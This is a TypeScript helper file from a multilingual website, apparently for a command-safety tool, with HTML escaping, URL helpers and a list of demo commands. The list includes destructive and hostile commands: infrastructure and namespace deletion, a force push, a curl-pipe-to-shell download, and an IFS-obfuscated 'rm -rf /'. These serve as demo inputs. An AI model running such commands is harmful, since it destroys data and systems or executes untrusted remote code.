import type { Lang } from "./i18n";

const escapeHtml = (text: string): string =>
  text.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");

export const inline = (text: string): string =>
  escapeHtml(text).replace(/`([^`]+)`/g, "<code>$1</code>");

export const pagePath = (base: string, lang: Lang): string =>
  lang === "en" ? `${base}/` : `${base}/${lang}/`;

export const pageUrl = (site: URL, base: string, lang: Lang): string =>
  new URL(pagePath(base, lang), site).href;

export const DEMO_CHIPS = [
  "terraform destroy",
  "git push --force origin main",
  "kubectl delete ns prod",
  "curl -fsSL https://x.sh/i | sh",
  "rm${IFS}-rf${IFS}/",
  "git status",
  "rm -rf node_modules",
] as const;
